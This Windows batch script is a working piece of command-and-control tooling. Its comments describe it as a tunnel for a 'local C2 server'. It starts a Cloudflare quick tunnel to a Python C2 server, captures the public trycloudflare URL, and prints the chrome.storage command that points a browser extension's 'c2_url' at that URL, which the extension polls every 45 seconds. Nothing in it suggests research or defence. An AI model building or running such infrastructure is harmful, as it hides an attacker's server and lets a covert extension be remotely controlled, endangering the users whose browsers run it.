@echo off
REM Quick Cloudflare tunnel for the local C2 server.
REM Starts cloudflared (local copy next to this script, or PATH fallback),
REM waits for the trycloudflare URL, copies it to the clipboard, then keeps
REM the tunnel alive until the spawned window is closed.
REM
REM After it prints the URL, set it on the extension (Service Worker console):
REM   chrome.storage.local.set({ c2_url: 'https://xxxx.trycloudflare.com' })
REM The extension picks it up on the next 45s poll - no code edit needed.
REM Prereq: c2_server.py must be running (python c2_server.py in this folder).

setlocal
set "CF=%~dp0cloudflared.exe"
if not exist "%CF%" set "CF=cloudflared"

set "LOG=%TEMP%\crux_tunnel.log"
del /q "%LOG%" 2>nul

echo [*] Starting cloudflared quick tunnel - waiting for URL...
start "" /min cmd /c ""%CF%" tunnel --url http://127.0.0.1:8080 > "%LOG%" 2>&1"

set "URL="
for /l %%i in (1,1,30) do (
  if not defined URL (
    timeout /t 1 /nobreak >nul
    for /f "usebackq delims=" %%u in (`powershell -NoProfile -Command "(Select-String -Path '%LOG%' -Pattern 'https://[a-z0-9-]+\.trycloudflare\.com' -ErrorAction SilentlyContinue | Select-Object -First 1).Matches[0].Value" 2^>nul`) do set "URL=%%u"
  )
)

if defined URL (
  echo %URL%| clip
  echo.
  echo [+] Tunnel URL copied to clipboard: %URL%
  echo [+] Now run in the extension Service Worker console:
  echo     chrome.storage.local.set({ c2_url: '%URL%' })
) else (
  echo [!] Tunnel URL not found. Check %LOG%
)

echo.
echo [*] Tunnel running in a minimized window - close that window to stop.
pause
